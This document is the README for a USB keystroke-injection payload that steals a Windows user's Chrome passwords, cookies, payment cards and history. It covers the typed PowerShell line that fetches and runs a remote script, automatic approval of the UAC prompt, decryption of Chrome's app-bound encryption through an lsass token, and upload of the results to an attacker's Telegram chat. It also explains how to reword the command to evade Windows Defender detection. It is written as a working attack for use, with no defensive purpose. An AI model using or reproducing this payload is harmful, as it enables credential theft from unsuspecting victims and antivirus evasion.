# Google Exfiltrator — Digispark ATtiny85 payload

Payload that takes the signed-in user's Chrome data — saved passwords, cookies, history, bookmarks,
form and payment data — decrypts what Chrome encrypts, and sends the result to a Telegram chat.

Build footprint: 2654 bytes of flash (44.1% of the usable 6012) and 135 bytes of RAM (26.4% of 512).

Target : Windows 10 / 11 (developed and tested against Windows 11 26H2, build 26300)

Needs : **administrator** — the UAC prompt is answered by the device via `Alt+Y`; Chrome is closed and
reopened. If elevation is refused, the raw databases still go.

Hardware : Digispark ATtiny85 clone, flashed as a HID keyboard

Result : a single archive per run — a readable `report.md` plus the raw databases — delivered to your
Telegram chat, nothing left on the target

---

## What it does

The run takes about 20 seconds. The on-board LED (pin 1) is solid while the device types and while the
script works, pulses three times when the run is over, and then goes dark.

### 1. Type one PowerShell line

`Win+R` → `cmd` → Enter, then:

```
powershell -nop -w h -c "$u='<your url>';$c='<chat id>';iex((iwr -useb "$u/GoogleExfil.ps1").Content)"
```

100 characters, and deliberately all it types. The work is a script hosted on your webhook service.
Typing a 4 KB crypto script by hand would be minutes of keystrokes and one dropped character from
failure; iteration on the script needs no reflash.

The variable names and the `iwr`/`Invoke-Expression` wording are not cosmetic — see the Defender caveat.

### 2. Elevate

The script re-launches itself with `Start-Process -Verb RunAs`, and **the device answers the prompt
itself**: the UAC dialog takes keyboard focus and `Alt+Y` is its "Yes" access key, so the sketch sends
`Alt+Y` three or four times, 1.5 s apart, starting 4 s after the command. Nothing needs clicking.

This is the same mechanism the Hak5 reference payload relies on (`ALT y` after a delay). It is a timed
guess, not a confirmation — USB carries nothing back — so it is repeated, and presses that miss land on
the hidden console and are discarded. Measured here: the fetch and process start take ~2 s, so 4 s is
one full second of margin; on a slow link the presses can arrive before the dialog and it will wait.

Elevation cannot be skipped: since Chrome 127 every stored password and cookie is encrypted with an
app-bound key, and that key sits behind SYSTEM DPAPI in the System CNG store — reachable only from
lsass's token. Admin on a local administrator is a consent click, not a password, because Windows
retains the licence.

If elevation is refused or cancelled, the run continues unelevated rather than dying: every file still
goes, passwords and cookies appear as `[v20]` placeholders, and the report says `v20 key: impersonate
open5`. That is also what a non-administrator target produces.

### 3. Close Chrome and copy

While Chrome runs, `Default\Network\Cookies` is held in a way no reader can open — `File.Copy`,
`File.Open` with every sharing flag, and `esentutl` all fail with *being used by another process*. The
script stops Chrome, copies, and relaunches it in a `finally`, so the browser comes back even if the run
fails. Tabs return on restore.

Copied: `Login Data`, `Web Data`, `History`, `Bookmarks`, `Local State`, `Network\Cookies`. Chrome is
re-launched a few seconds later through `explorer`-style `cmd start`, so it comes back as the user rather
than as the elevated script.

### 4. Decrypt

`Local State` gives the app-bound blob. SYSTEM DPAPI through an impersonated lsass token, then the
user's DPAPI, yields the content flag and a key encrypted with the System CNG key `Google Chromekey2`.
That decrypts to the 32-byte AES master key. Passwords and cookies then open under AES-256-GCM.

`v10` and `v11` values are handled too, for targets that still use the older scheme.

### 5. Deliver

The first 15 passwords are posted straight into the chat, so the result is readable on a phone without
opening anything. The rest — every password, cookie, card, history row and bookmark, plus the raw
databases — goes into a markdown report zipped with the files and uploaded behind it.

History is the only file not shipped raw: it is 50 MB of SQLite and already plaintext in the report, so
it would double the archive for nothing. Everything else rides along for offline re-decryption. The
archive is deleted afterwards; a failed one is left in `%TEMP%`.

---

## Set it up first

Two placeholders in `GoogleExfil.ino`, both typed, both double-quoted:

```c
#define URL  "https://YOUR-APP.onrender.com/PATH/TOKEN"
#define CHAT "YOUR-CHAT-ID"
```

`URL` is **service, path prefix and bot token** — the `.ino` appends `/GoogleExfil.ps1`. Keep it short:
it is typed, and every character is 20 ms. The bot token is already ~46 characters, which is why the
command is at the practical limit for one typed line; a long custom path costs more.

`CHAT` is the chat the results go to. It is a field on each request, so the server needs no chat id in
its environment and there is no second secret to type. The token in the URL is the only secret the
device carries, and it serves as both the route and the credential.

The script resolves its own URL from wherever it was fetched, so a plain static host serving
`GoogleExfil.ps1`, `aesg.cs`, `sys.cs` and `sq.cs` in one directory beside a small progress endpoint
also works, if you would rather not run this one.

### The service

`telegram-webhook/` in the repo root already does the upload half. The Google
Exfiltrator needs the same service plus the script route, so deploy that folder — it now carries
`GoogleExfil.ps1`, `aesg.cs`, `sys.cs` and `sq.cs` and serves them:

| Method | Path | Purpose |
|---|---|---|
| `GET` | `/<TOKEN>` | the script |
| `GET` | `/<TOKEN>/<name>.cs` | one helper |
| `POST` | `/<TOKEN>` | archive upload, chat id in a form field |

`TELEGRAM_BOT_TOKEN` and `TELEGRAM_CHAT_ID` are environment variables on the host. The route token and
the API token are the same value.

---

## Verify it worked

A chat message arrives first: `HOSTNAME - N passwords` and the first 15 of them in plain text. Read
those before anything else — real values mean the key chain worked.

The archive follows with `report.md` inside. Its header repeats whether the v20 and v10 keys were
recovered, and any decrypt failure is listed with its host. A run saying `recovered` and `no failures`
is complete.

`Passwords (0)` against a recovered key means the decrypt never ran; `[v20]` values mean it was skipped
for want of admin.

A **non-administrator** target produces exactly that: a readable message of `[v20]` placeholders, then
the raw files. Nothing is lost — the keys are not there, not the data.

Raw `Cookies`, `Login Data`, `Web Data` and `Bookmarks` ride along for offline re-decryption with the
`chrome-abe-offline-decrypt` tool if anything failed.

---

## Caveats

- **Windows Defender kills the run on wording, not behaviour.** The first version typed
  `iex((irm "$Api/GoogleExfil.ps1"))` and Defender matched it as `Trojan:Win32/ClickFix.DBZ!MTB` — the
  pattern of a ClickFix phishing page that tells you to paste an `irm | iex` line. The process was
  terminated before any of the script ran, and all you saw was `Access is denied.` in the console.

  The shape that survives is `iex((iwr -useb "$u/GoogleExfil.ps1").Content)`. Measured on Windows 11
  26H2 with Defender 4.18.26100.4: the old line was denied 4 times out of 4 and logged a detection each
  time; the new one ran 5 times out of 5 with **zero** detections. Short variable names (`$u`, `$c`)
  help as well — the long `$Api`/`$Chat` pair only ever appeared in the flagged line.

  This is heuristic, not a guarantee. If a future Defender update starts flagging the new shape too,
  change the structure rather than the words: `iwr -useb` → `.Content` → `Invoke-Expression` as
  separate statements is the next thing to try, and a `<script>` tag wrapper is the fallback.

- **The deployed service must actually be the patched one.** A run against the old deployment returns
  `405 Method Not Allowed` on `GET /<token>` and `404` on `/<token>/GoogleExfil.ps1`, because the old
  app had no GET route. `curl -s -o /dev/null -w "%{http_code}" <url>/GoogleExfil.ps1` should print
  `200` before you trust a run.

- **The UAC prompt is answered blind.** `Alt+Y` presses are timed, not observed. A slow fetch can push
  the dialog past `UAC_WAIT_MS`, in which case it waits for a click; a machine with UAC set to
  always-ask-for-credentials (rather than consent) shows a password box instead, which `Alt+Y` cannot
  fill. Both are rare, and both still leave the unelevated fallback delivering the raw files.

- **Chrome is closed for a few seconds of every run.** Tabs restore natively on relaunch; an
  incognito-only session does not. Relaunch is deferred six seconds so it starts as the user, not
  elevated — a re-run inside that window would back up a still-locked Cookies file.

- **A non-administrator target cannot decrypt.** The lists are complete but the values are `[v20]`;
  the keys are not present for that user.

- **Values are truncated, and cookies are capped at the first 3000.** Values are cut at 512 characters,
  Google and session cookies sorted first. Full values on every cookie would turn the report into pages
  of base64 for cookies already identified by host and name.

- **History is capped at 20000 rows, newest first**, and is not shipped raw.

- **`%TEMP%` is used for the run.** The measured archive was 2.9 MB from a 5,100-cookie profile. A
  profile with a very large cookie database could approach the webhook's 50 MB Telegram ceiling; lower
  the cookie cap if that matters.

- **The server has a 30-second timeout** on its own upload to Telegram. Fine at 2.9 MB.

- **Layout and Caps Lock.** `DigiKeyboard` resolves ASCII through a fixed US scancode table, so a
  non-US layout mangles symbols. The command is quoted to survive spaces, and Caps Lock survives —
  PowerShell is case-insensitive for variables, but the token in the URL may not be.

- **The LED is a budget, not a confirmation.** Nothing comes back over USB, so the MCU cannot observe
  the upload. `BUSY_MS` is 60 s against a measured 15 s, after which the lights pulse and go out whether
  or not the archive arrived.

- **Chrome 158 was the reference.** Google changes this encryption regularly — the `Google Chromekey*
  ` names, the flag values and the XOR tables all moved within the last year. A newer Chrome can need a
  new flag or key name.

- **It leaves nothing behind** but a `%TEMP%` folder when the upload failed and, briefly, a `cmd`
  window.

---

## The LED

| State | Signal | Meaning |
|---|---|---|
| Plug-in | two fast blinks | alive, about to type |
| Working | **solid on** | do not unplug |
| Finished | three slow pulses, then **dark** | pull the device |

The finish signal fires once and the light stays off. A board left powered on a desk is dark instead of
blinking indefinitely, so a light is only ever a fresh state to read.

---

## Build and flash

Board is **Digispark (Default - 16.5MHz)**. The `upload.maximum_size` is 6012: the stock bootloader
occupies the top 2 KB, so that — not the chip's 8 KB — is the ceiling. At 2654 bytes there is room for
more.

The script constant lives in `PROGMEM` and is streamed a byte at a time by `typeProgmem()`, following the
Picture Exfiltration payload. Only the helper `.cs` sources are compiled by `Add-Type` on the target,
not here.

---

## Reversing it

Nothing to undo: no registry keys, no policy, no persistence. Chrome is closed once and reopened. The
only trace is the Telegram copy and, if an upload failed, one `%TEMP%\gx-*.zip` with its `gx_<id>` folder.

```powershell
Remove-Item "$env:TEMP\gx-*.zip", "$env:TEMP\gx_*" -Recurse -Force
```
